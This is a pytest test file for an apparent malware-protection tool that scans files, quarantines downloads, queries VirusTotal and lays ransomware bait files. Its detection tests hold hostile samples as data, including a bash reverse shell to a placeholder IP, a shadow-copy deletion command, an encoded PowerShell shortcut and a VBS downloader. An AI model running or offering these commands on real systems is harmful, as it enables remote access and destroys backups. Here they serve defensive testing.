import io
import json
import os
import random
import shutil
import subprocess
import sys
import threading
import time
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

from sysnet import engines, scan, shield, vault
from sysnet.probe import LINUX, WIN

EICAR = scan.EICAR.encode()


def analyse(path, name=""):
    """In this process: quicker, and Windows would stop a test file that lies on the disk"""
    return scan.analyse(str(path), name)


class NoEngine:
    name, tool = "none", ""

    def __init__(self, bad=()):
        self.bad = bad

    def ready(self):
        return bool(self.bad)

    def signatures(self):
        return 0

    def scan(self, paths, *a, **k):
        return [engines.Hit(p, "Test.Malware", "Test") for p in paths if os.path.basename(p) in self.bad], True


def make(tmp_path, bad=(), **more):
    downloads = tmp_path / "Downloads"
    downloads.mkdir(exist_ok=True)
    news = []
    s = shield.Shield(tmp_path / "data", str(downloads), engine=NoEngine(bad), known=engines.KnownBad(tmp_path, get=lambda *a: ""), tell=lambda k, r: k != "step" and news.append((k, r)), analyse=analyse, **more)
    s.news = news
    s.options.update(active=False, usb=False, trap=False)
    s.look()
    return s, downloads


def turn(s, seconds=6, until=None):
    """Until every new file has come to rest and was examined"""
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        s.look()
        s.work()
        if until and until():
            return True
        time.sleep(0.05)
    return not until


def state(s, name):
    return next((r["state"] for r in s.cases.listed() if r["name"] == name), "")


# ------------------------------------------------------------ one file

def test_signs_in_files(tmp_path):
    def look(name, data):
        r = scan.Report()
        scan.inspect(r, data if isinstance(data, bytes) else data.encode(), name)
        return r
    assert look("x.com", EICAR).verdict == scan.BAD
    for name, data, sign in (("invoice.pdf.exe", b"MZ" + bytes(300), "double"), ("photo.jpg", b"MZ" + bytes(300), "disguise"), ("a\u202egpj.exe", b"MZ" + bytes(99), "rtl"),
                             ("x.sh", "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/443 0>&1", "command"), ("x.pdf", b"%PDF-1.7 << /S /Launch >>", "pdf_launch"),
                             ("x.vbs", 'CreateObject("WScript.Shell")\nCreateObject("MSXML2.XMLHTTP").open "GET","http://x/"', "downloader"), ("x.lnk", b"L\0\0\0\x01\x14\x02\0" + "powershell -enc AAAA".encode("utf-16-le"), "shortcut"),
                             ("x.rtf", b"{\\rtf1 {\\object\\objupdate", "rtf_object"), ("x.exe", b"MZ" + bytes(99) + b"vssadmin delete shadows /all", "vssdelete")):
        r = look(name, data)
        assert sign in [k for k, _ in r.signs] and r.verdict == scan.ODD, (name, r)
    for name, data in (("readme.txt", "hello"), ("install.sh", "#!/bin/sh\nset -e\napt-get install -y foo\n"), ("v1.2.tar.gz", b"\x1f\x8b" + bytes(50)), ("tar", b"\x7fELF" + bytes(100)), ("my.report.pdf", b"%PDF-1.7")):
        assert look(name, data).verdict == scan.FINE, name


def packed(files, **more):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return b.getvalue()


def test_archives_and_bombs():
    def look(data, name="x.zip"):
        r = scan.Report()
        scan.inspect(r, data, name)
        return r
    assert look(packed({"a.txt": "x", "test.com": EICAR})).verdict == scan.BAD
    assert look(packed({"deep.zip": packed({"b.com": EICAR})})).verdict == scan.BAD
    assert "double" in [k for k, _ in look(packed({"bill.pdf.exe": b"MZ"})).signs]
    began = time.monotonic()
    assert "bomb" in [k for k, _ in look(packed({f"{i}": bytes(20_000_000) for i in range(4)})).signs] and time.monotonic() - began < 5
    office = look(packed({"[Content_Types].xml": "x", "word/vbaProject.bin": b"_VBA_PROJECT AutoOpen WScript.Shell"}), "x.docm")
    assert office.form == "Office" and {"macro", "macro_auto", "macro_shell"} <= {k for k, _ in office.signs}


def test_broken_files_never_raise():
    rnd = random.Random(7)
    heads = [m for m, *_ in scan.FORMS] + [b""]
    good = packed({"a.exe": b"MZ" * 50, "b.docm": packed({"[Content_Types].xml": "x"})})
    for i in range(1500):
        data = bytearray(rnd.choice(heads) + rnd.randbytes(rnd.randrange(400)) if i % 2 else good)
        for _ in range(rnd.randrange(8)):
            if data:
                data[rnd.randrange(len(data))] = rnd.randrange(256)
        r = scan.Report()
        scan.inspect(r, bytes(data), rnd.choice(["a.exe", "b", ".x", "c.zip", "d.pdf.exe", "ü\n.lnk", "."]))
        assert 0 <= r.score <= 100
        json.dumps(scan.as_dict(r))


@pytest.mark.parametrize("data", [b"Login Data" * 200_000, b"<Chr(1) & Chr(2)" * 100_000, b"A" * 3_000_000, b"#!/bin/sh\n" + b"a;" * 500_000, b"%PDF" + b"/JavaScript " * 200_000])
def test_large_repetitive_files_are_quick(data):
    began = time.monotonic()
    scan.inspect(scan.Report(), data, "x.sh")
    assert time.monotonic() - began < 15


def test_the_analysis_runs_in_a_process_of_its_own(tmp_path):
    (tmp_path / "bill.pdf.exe").write_bytes(b"MZ" + bytes(200))
    r = scan.isolated(tmp_path / "bill.pdf.exe")
    assert r.verdict == scan.ODD and len(r.sha256) == 64 and not r.error
    assert scan.isolated(tmp_path / "missing").error
    out = tmp_path / "answer.json"                                       # the way the Windows program does it
    assert scan.worker([str(tmp_path / "bill.pdf.exe"), "bill.pdf.exe", str(out)]) == 0 and json.loads(out.read_text())["sha256"] == r.sha256

    def endless(cmd, **k):
        raise subprocess.TimeoutExpired(cmd, 1)
    assert scan.isolated(tmp_path / "bill.pdf.exe", run=endless).signs == [["endless", ""]]


@pytest.mark.skipif(not LINUX or not shutil.which("bwrap"), reason="needs bubblewrap")
def test_the_room_has_no_way_out(tmp_path):
    (tmp_path / "x").write_text("sample")
    secret = Path.home() / ".sysnet-test-secret"
    secret.write_text("x")
    code = ("import os, socket\nassert open('/tmp/sample').read() == 'sample'\n"
            f"assert not os.path.exists({str(secret)!r}), 'sees the home folder'\n"
            "try:\n open('/tmp/sample', 'w')\n raise SystemExit('may write')\nexcept OSError: pass\n"
            "try:\n socket.create_connection(('1.1.1.1', 443), 2)\n raise SystemExit('has a network')\nexcept OSError: pass\n"
            "assert len([p for p in os.listdir('/proc') if p.isdigit()]) < 5, 'sees other programs'\nprint('closed')")
    try:
        p = subprocess.run([*scan.cage(str(tmp_path / "x")), os.path.realpath(sys.executable), "-S", "-c", code], capture_output=True, text=True, timeout=20)
        if "Operation not permitted" in p.stderr or "Permission denied" in p.stderr and "bwrap" in p.stderr:
            pytest.skip("this system does not let ordinary users make such a room")
        assert p.stdout.strip() == "closed", p.stderr
    finally:
        secret.unlink()


# ----------------------------------------------------------- quarantine

def test_quarantine(tmp_path):
    v, f = vault.Vault(tmp_path / "data"), tmp_path / "evil.sh"
    f.write_bytes(EICAR * 3)
    f.chmod(0o755)
    e = v.take(str(f), "test")
    assert not f.exists() and EICAR[:20] not in v.file(e["id"]).read_bytes()
    if not WIN:
        assert v.file(e["id"]).stat().st_mode & 0o777 == 0o600 and v.room.stat().st_mode & 0o777 == 0o700
    f.write_text("another one")                                          # its old place is taken: nothing is overwritten
    v = vault.Vault(tmp_path / "data")                                    # after a restart
    back = v.restore(e["id"])
    assert Path(back).name == "evil (1).sh" and Path(back).read_bytes() == EICAR * 3 and f.read_text() == "another one"
    if not WIN:
        assert not Path(back).stat().st_mode & 0o111
    e = v.take(back, "")
    v.file(e["id"]).write_bytes(b"swapped")
    with pytest.raises(vault.Refused, match="damaged"):
        v.restore(e["id"])
    assert not Path(back).exists()
    v.delete(e["id"])
    assert not v.listed() and not v.file(e["id"]).exists()
    with pytest.raises(vault.Refused, match="gone"):
        v.take(str(tmp_path / "nothing"))


@pytest.mark.skipif(WIN, reason="links need rights there")
def test_quarantine_follows_no_links(tmp_path):
    v, real = vault.Vault(tmp_path / "data"), tmp_path / "real"
    real.write_text("x")
    (tmp_path / "link").symlink_to(real)
    os.mkfifo(tmp_path / "pipe")
    for name in ("link", "pipe"):
        with pytest.raises(vault.Refused):
            v.take(str(tmp_path / name))
    assert real.read_text() == "x" and not [p for p in v.room.glob("*.locked")]


def test_a_list_made_by_somebody_else_cannot_reach_out(tmp_path):
    room = tmp_path / "data" / "quarantine"
    room.mkdir(parents=True)
    (tmp_path / "victim").write_text("x")
    row = {"id": "../../victim", "path": "/x", "name": "x", "sha256": "", "why": "", "at": 1, "size": 1, "mode": 0}
    (room / "list.json").write_text(json.dumps([row, 5, {"id": None}]))
    v = vault.Vault(tmp_path / "data")
    assert v.listed() == []
    v.delete("../../victim")
    assert (tmp_path / "victim").exists()


# ------------------------------------------------------------ downloads

def test_a_download_is_examined_and_comes_back(tmp_path):
    (tmp_path / "Downloads").mkdir()
    (tmp_path / "Downloads" / "old.txt").write_text("was there before")
    os.utime(tmp_path / "Downloads" / "old.txt", (1e9, 1e9))
    s, d = make(tmp_path, bad=("bad.bin",))
    (d / "report.txt").write_text("hello")
    (d / "bill.pdf.exe").write_bytes(b"MZ" + bytes(300))
    (d / "bad.bin").write_bytes(b"something")
    (d / "film.mkv.part").write_bytes(b"1")
    (d / "film.mkv").write_bytes(b"")
    assert turn(s, 12, lambda: state(s, "bad.bin") == shield.LOCKED and state(s, "report.txt") == shield.RELEASED and state(s, "bill.pdf.exe") == shield.ASKING)
    assert sorted(p.name for p in d.iterdir() if p.name != ".sysnet-checking") == ["film.mkv", "film.mkv.part", "old.txt", "report.txt"]
    assert (d / "report.txt").read_text() == "hello" and [k for k, _ in s.news].count("new") == 3
    held = s.cases.get(next(r["id"] for r in s.cases.listed() if r["name"] == "bill.pdf.exe"))
    if not WIN:
        assert os.stat(held["place"]).st_mode & 0o777 == 0o600 and os.stat(os.path.dirname(held["place"])).st_mode & 0o777 == 0o700
    (d / "bill.pdf.exe").write_bytes(b"a different one")                 # the user gets it, but over nothing else
    given = s.give(held["id"])
    assert Path(given).name == "bill.pdf (1).exe" and (d / "bill.pdf.exe").read_bytes() == b"a different one"
    n = len(s.cases.rows)
    turn(s, 3.5, lambda: False)
    assert [r["name"] for r in s.cases.rows[n:]] == ["bill.pdf.exe"]     # what came back is not taken again, the new one is


def test_what_the_user_allowed_stays(tmp_path):
    s, d = make(tmp_path, bad=("bad.bin",))
    (d / "bad.bin").write_bytes(b"something")
    assert turn(s, 8, lambda: state(s, "bad.bin") == shield.LOCKED)
    path = s.restore(s.vault.listed()[0]["id"])
    turn(s, 3, lambda: False)
    assert os.path.exists(path) and not s.vault.listed()
    shutil.copy(path, d / "copy.bin")
    assert turn(s, 8, lambda: state(s, "copy.bin") == shield.RELEASED)


def test_nothing_is_lost_when_the_power_fails(tmp_path):
    s, d = make(tmp_path)
    (d / "thesis.pdf").write_bytes(b"%PDF important")
    r = s.isolate(str(d / "thesis.pdf"))
    assert r and not (d / "thesis.pdf").exists()                         # here the computer goes off
    again, _ = make(tmp_path)
    again.work()
    assert (d / "thesis.pdf").read_bytes() == b"%PDF important"
    r = again.isolate(str(d / "thesis.pdf"))
    (tmp_path / "data" / "protection.json").unlink()                     # and the list is gone as well
    third, _ = make(tmp_path)
    third.work()
    assert (d / "thesis.pdf").read_bytes() == b"%PDF important"


@pytest.mark.skipif(not LINUX, reason="leases and links")
def test_files_in_use_and_links_are_left_alone(tmp_path):
    s, d = make(tmp_path)
    (d / "link").symlink_to("/etc/passwd")
    with open(d / "growing.bin", "wb") as f:
        f.write(b"1" * 100)
        f.flush()
        turn(s, 3.5, lambda: False)
        assert (d / "growing.bin").exists() and not s.cases.rows
    assert turn(s, 8, lambda: state(s, "growing.bin") == shield.RELEASED) and (d / "link").is_symlink()


def test_a_document_that_is_saved_again_stays(tmp_path):
    s, d = make(tmp_path)
    (d / "plan.odt").write_text("one")
    assert turn(s, 8, lambda: state(s, "plan.odt") == shield.RELEASED)
    turn(s, 4, lambda: False)
    (d / ".tmp123").write_text("two")
    os.replace(d / ".tmp123", d / "plan.odt")                             # the way editors save
    end = time.monotonic() + 5
    while time.monotonic() < end:
        s.look()
        assert (d / "plan.odt").read_text() == "two"
        time.sleep(0.1)
    assert len(s.cases.rows) == 1


def test_an_unpacked_folder_stays_and_is_examined(tmp_path):
    s, d = make(tmp_path)
    (d / "tool").mkdir()
    (d / "tool" / "readme.txt").write_text("x")
    (d / "tool" / "holiday.jpg.exe").write_bytes(b"MZ" + bytes(50))
    assert turn(s, 15, lambda: state(s, "holiday.jpg.exe") == shield.ASKING) and (d / "tool" / "holiday.jpg.exe").exists()
    r = s.cases.rows[-1]
    assert not r["place"] and s.lock_away(r) == "" and not (d / "tool" / "holiday.jpg.exe").exists()


def test_outside_the_downloads_only_with_permission(tmp_path):
    for allowed in (False, True):
        home = tmp_path / str(allowed)
        spot = home / "spot"
        spot.mkdir(parents=True)
        s, _ = make(home, bad=("worm.exe",), spots=[str(spot)])
        s.options.update(active=True, respond=allowed)
        s.look_at_programs = lambda: None
        s.look()
        (spot / "worm.exe").write_bytes(b"MZ%d" % allowed)
        assert turn(s, 15, lambda: s.cases.rows and s.cases.rows[-1]["verdict"] == scan.BAD and s.cases.rows[-1]["state"] != shield.CHECKING)
        assert s.cases.rows[-1]["state"] == (shield.LOCKED if allowed else shield.ASKING) and (spot / "worm.exe").exists() != allowed


def test_scan_finds_and_can_be_stopped(tmp_path):
    s, d = make(tmp_path)
    (d / "sub").mkdir()
    (d / "sub" / "a.com").write_bytes(b"MZ")
    (d / "sub" / "b.pdf.exe").write_bytes(b"MZ" + bytes(20) + b"vssadmin delete shadows")
    job = s.start_scan("paths", [str(d)])
    assert s.start_scan("quick") is None
    job.run()
    assert [os.path.basename(p) for p in job.found] == ["b.pdf.exe"] and not job.running
    job = s.start_scan("paths", [str(d)])
    job.cancel.set()
    job.run()
    assert not job.found


def test_system_files_are_never_moved(tmp_path):
    s, _ = make(tmp_path)
    path = os.path.join(os.environ["SystemRoot"], "System32", "notepad.exe") if WIN else "/usr/bin/env"
    r = s.cases.add(path, "scan", "", 1)
    assert s.lock_away(r) == "system" and os.path.exists(path)


def test_sysnet_does_not_suspect_itself(tmp_path):
    s, d = make(tmp_path)
    (d / "clone").mkdir()
    for name in ("block.py", "scan.py", "ioc.py"):
        shutil.copy(Path(shield.__file__).parent / name, d / "clone" / name)
    assert scan.analyse(str(d / "clone" / "block.py")).score >= 40       # by itself it would
    s.start_scan("paths", [str(d / "clone" / "block.py")]).run()
    s.consider(str(d / "clone" / "block.py"), "folder")
    s.work()
    assert not s.cases.rows


def test_damaged_lists_do_not_stop_the_start(tmp_path):
    (tmp_path / "data").mkdir()
    for text in ("", "[]", "{", '{"rows": 5, "allowed": [], "seen": 1, "times": [], "counts": 3}', json.dumps({"rows": [{"id": 1}, None, {"state": "x"}], "allowed": {"x": 1}, "seen": {"a": "b"}, "times": {"a": None}, "counts": {"a": "b"}})):
        (tmp_path / "data" / "protection.json").write_text(text)
        (tmp_path / "data" / "traps.json").write_text(text)
        s, _ = make(tmp_path)
        assert not s.cases.rows and not s.cases.allowed


# ------------------------------------------------------------ the judges

def test_who_is_believed():
    R, H, O = scan.Report, engines.Hit, engines.Opinion
    odd = R(score=60)
    assert shield.decide(R(), [], "", None)[0] == scan.FINE and shield.decide(odd, [], "", None)[0] == scan.ODD
    assert shield.decide(R(), [H("x", "Win.Trojan", "ClamAV")], "", None)[0] == scan.BAD and shield.decide(R(), [H("x", "PUA.Win.Tool", "ClamAV")], "", None)[0] == scan.ODD
    assert shield.decide(R(), [], "WannaCry", None)[0] == scan.BAD
    assert shield.decide(odd, [], "", O(known=True, total=70))[0] == scan.FINE                 # seventy scanners know it
    assert shield.decide(odd, [], "", O(known=True, total=3))[0] == scan.ODD and shield.decide(odd, [], "", O())[0] == scan.ODD
    assert [shield.decide(R(), [], "", O(known=True, total=70, bad=n))[0] for n in (1, 2, 5)] == [scan.FINE, scan.ODD, scan.BAD]
    assert shield.decide(R(), [], "", O(known=True, total=70, bad=2, sandbox=["Box: malicious"]))[0] == scan.BAD
    assert shield.decide(R(signs=[["eicar", ""]]), [], "", O(known=True, total=70))[0] == scan.BAD


def test_known_malware_list(tmp_path):
    text = "# comment\n" + "a" * 64 + ";Evil - http://x/y\n" + "b" * 32 + ";Old\nd41d8cd98f00b204e9800998ecf8427e;empty file\nnonsense\n" + "c" * 63 + ";short\n"
    k = engines.KnownBad(tmp_path, get=lambda *a: text)
    assert k.refresh() and k.find("x", "b" * 32) == "Old" and k.find("a" * 64) == "Evil" and not k.find("d41d8cd98f00b204e9800998ecf8427e")
    assert not k.refresh()
    other = engines.KnownBad(tmp_path, get=lambda *a: "<html>error</html>")
    os.utime(other.path, (1e9, 1e9))
    assert not other.refresh() and len(other.names) == 2                 # an error page does not replace it


@pytest.mark.skipif(not LINUX or not shutil.which("clamscan"), reason="needs ClamAV")
def test_clamav_for_real(tmp_path):
    base = tmp_path / "base"
    base.mkdir()
    (base / "own.ndb").write_text("Own.Test:0:0:" + EICAR[:60].hex() + "\n")
    c = engines.Clam(str(base))
    (tmp_path / "a: b FOUND.txt").write_bytes(EICAR)
    (tmp_path / "fine.txt").write_text("x")
    (tmp_path / "new\nline").write_bytes(EICAR)
    hits, worked = c.scan([str(tmp_path / n) for n in ("a: b FOUND.txt", "fine.txt", "new\nline", "missing")])
    assert worked and [os.path.basename(h.path) for h in hits] == ["a: b FOUND.txt"] and hits[0].name.startswith("Own.Test")
    stop = threading.Event()
    stop.set()
    c.scan([str(tmp_path)], stop, whole=True)                            # ends at once


def test_what_defender_says():
    text = ["Scan starting...", "Scan finished.", "Scanning C:\\x found 1 threats.", "Threat                  : Virus:DOS/EICAR_Test_File", "Resources               : 1 total", "    file                : C:\\x\\a.com"]
    assert engines.parse_defender(text, "C:\\x") == [engines.Hit("C:\\x\\a.com", "Virus:DOS/EICAR_Test_File", "Microsoft Defender")]
    assert engines.parse_defender(["Scan finished.", "found no threats."], "x") == []


# ------------------------------------------------------------ VirusTotal

class Fake(BaseHTTPRequestHandler):
    """Behaves like the API, as far as it is used"""
    def log_message(self, *a):
        pass

    def reply(self, code, data):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        s = self.server
        s.asked.append((self.command, self.path, self.headers.get("x-apikey"), b""))
        if s.code != 200:
            self.reply(s.code, {"error": {"code": "x"}})
        elif self.path.startswith("/api/v3/files/upload_url"):
            self.reply(200, {"data": s.upload})
        elif self.path.startswith("/api/v3/files/"):
            self.reply(200, s.answer) if s.known else self.reply(404, {})
        elif self.path.startswith("/api/v3/analyses/"):
            s.known = True
            self.reply(200, {"data": {"attributes": {"status": "completed"}}})

    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"]))
        self.server.asked.append((self.command, self.path, self.headers.get("x-apikey"), body))
        self.reply(200, {"data": {"id": "YWJjZGVmZ2hpamtsbW5vcA=="}})


@pytest.fixture
def vt():
    server = HTTPServer(("127.0.0.1", 0), Fake)
    server.asked, server.known, server.code, server.upload = [], False, 200, "https://evil.example/upload"
    server.answer = {"data": {"attributes": {"last_analysis_stats": {"malicious": 41, "suspicious": 1, "undetected": 28, "harmless": 0}, "popular_threat_classification": {"suggested_threat_label": "trojan.x\u202e"},
                                             "sandbox_verdicts": {"Zenbox": {"category": "malicious", "sandbox_name": "Zenbox", "malware_names": ["X"]}, "b": 5}}}}
    threading.Thread(target=server.serve_forever, daemon=True).start()
    c = engines.VirusTotal("secret", host=f"127.0.0.1:{server.server_port}", secure=False, sleep=lambda s: None)
    c.PER_MINUTE = 100
    yield server, c
    server.shutdown()


def test_virustotal_is_asked_and_gets_the_file(vt, tmp_path):
    server, c = vt
    f = tmp_path / "Anna Private Letter.exe"
    f.write_bytes(b"MZ" + bytes(5000))
    sha = scan.sha256(f)
    assert not c.ask(sha).known and len(server.asked) == 1
    o = c.send(str(f), sha)
    assert (o.known, o.bad, o.total, o.sent, o.error) == (True, 41, 70, True, "") and o.sandbox == ["Zenbox: malicious X"] and "\u202e" not in o.name
    posted = next(a for a in server.asked if a[0] == "POST")
    assert b"MZ" + bytes(5000) in posted[3] and b"Anna" not in posted[3] and posted[2] == "secret"       # the name stays at home


def test_virustotal_trouble(vt, tmp_path):
    server, c = vt
    for code, word in ((401, "key"), (429, "limit"), (500, "offline")):
        server.code = code
        assert c.ask("a" * 64).error == word
    server.code = 200
    assert c.ask("../../users/me").error == "file"
    f = tmp_path / "large"
    f.write_bytes(b"x" * 100)
    c.SMALL = 10
    assert c.send(str(f), "a" * 64).error == "offline" and not [a for a in server.asked if a[0] == "POST"]     # a foreign address gets neither file nor key
    c.LARGE = 50
    assert c.send(str(f), "a" * 64).error == "large"
    for answer in ({}, {"data": []}, {"data": {"attributes": {"last_analysis_stats": [], "sandbox_verdicts": 5, "popular_threat_classification": "x"}}}, {"data": {"attributes": {"last_analysis_stats": {"malicious": "9", "harmless": -4}}}}):
        o = engines.read_opinion(answer, engines.Opinion())
        assert o.bad == 0 and o.total == 0


def test_virustotal_keeps_to_the_limit():
    now = [0.0]
    c = engines.VirusTotal("k", clock=lambda: now[0], sleep=lambda s: now.__setitem__(0, now[0] + s))
    for _ in range(9):
        assert c.wait()
    assert 120 <= now[0] < 130
    c.PER_DAY = 9
    c._asked = type(c._asked)(c._asked, maxlen=9)
    assert not c.wait()


def test_what_is_uploaded(tmp_path, vt):
    server, c = vt
    s, d = make(tmp_path, vt=lambda: c)
    for programs, documents, name, data, uploads in ((True, False, "letter.pdf", b"%PDF-1", 0), (True, False, "a.exe", b"MZ1", 1), (False, False, "b.exe", b"MZ2", 0), (False, True, "c.pdf", b"%PDF-2", 1), (True, True, "d.exe", b"MZ3", 1)):
        server.asked.clear()
        server.known = False
        s.options.update(programs=programs, documents=documents)
        (d / name).write_bytes(data)
        assert turn(s, 10, lambda n=name: state(s, n) not in ("", shield.CHECKING))
        assert sum(a[0] == "POST" for a in server.asked) == uploads, name
    server.asked.clear()
    s.options.update(programs=True, documents=True, hash=True)           # only the hash, whatever else is allowed
    (d / "only.exe").write_bytes(b"MZ5")
    assert turn(s, 10, lambda: state(s, "only.exe") not in ("", shield.CHECKING))
    assert server.asked and not any(a[0] == "POST" for a in server.asked)
    server.asked.clear()
    s.options["ask"] = False
    (d / "quiet.exe").write_bytes(b"MZ4")
    assert turn(s, 10, lambda: state(s, "quiet.exe") == shield.RELEASED) and not server.asked      # not even the fingerprint


def test_what_could_be_private_needs_the_permission_for_documents(tmp_path):
    """A document stays one when it looks suspicious, and so does an archive that holds one"""
    def archive(*names):
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as z:
            for n in names:
                z.writestr(n, b"x")
        return out.getvalue()
    odd = b"%PDF-1.7\n1 0 obj <</OpenAction 2 0 R /JavaScript (app.launchURL) /JS (x) /Launch /EmbeddedFile>> endobj\n"
    s, _ = make(tmp_path)
    assert shield.OPTIONS["hash"] is False and shield.OPTIONS["documents"] is False
    for name, data, private in (("a.exe", b"MZ1", False), ("a.sh", b"#!/bin/sh\necho\n", False), ("odd.pdf", odd, True), ("macro.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1 _VBA_PROJECT AutoOpen WScript.Shell", True),
                                ("setup.msi", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1", False), ("note.txt", b"hello", True), ("thing", b"\x01\x02", True), ("x.docx", archive("[Content_Types].xml", "word/document.xml"), True),
                                ("tool.zip", archive("tool/run.exe", "tool/README.txt", "tool/LICENSE"), False), ("mine.zip", archive("run.exe", "passport.pdf"), True), ("photos.zip", archive("a.jpg"), True),
                                ("keys.zip", archive("run.sh", "id.pem"), True), ("deep.zip", archive("run.exe", "more.zip"), True), ("win.zip", archive("a\\cv.pdf", "a\\run.exe"), True), ("broken.zip", b"PK\x03\x04 nothing", True),
                                ("x.7z", b"7z\xbc\xaf\x27\x1c", True), ("x.tar.gz", b"\x1f\x8b123", True), ("disk.iso", b"\0" * 64, True)):
        f = tmp_path / name
        f.write_bytes(data)
        r = scan.analyse(f, name)
        assert scan.personal(f, name, r) is private, (name, r.kind, r.form)
        s.options.update(programs=True, documents=False, hash=False)
        assert s.may_upload(str(f), name, r) is not private
        s.options["documents"] = True
        assert s.may_upload(str(f), name, r)
        s.options["hash"] = True
        assert not s.may_upload(str(f), name, r)
    assert scan.analyse(tmp_path / "odd.pdf", "odd.pdf").verdict == scan.ODD


# ------------------------------------------------------------- the trap

def test_trap(tmp_path):
    a, b = tmp_path / "Documents", tmp_path / "Pictures"
    a.mkdir()
    b.mkdir()
    t = shield.Trap(tmp_path / "data")
    (tmp_path / "data").mkdir()
    t.lay([str(a), str(b), ""])
    assert len(t.set) == 2 and not t.look()
    bait = Path(next(iter(t.set)))
    os.unlink(bait)                                                     # the user tidies up: no alarm
    assert not t.look()
    other = Path(list(t.set)[1])
    with open(other, "r+b") as f:                                       # Windows does not let hidden files be made anew
        f.write(b"encrypted")
        f.truncate()
    hit = t.look()
    assert hit and hit["home"] in (str(other), str(bait)) and "pid" in hit and not t.look()
    t.remove()
    assert other.read_bytes() == b"encrypted"                           # no longer ours: left alone
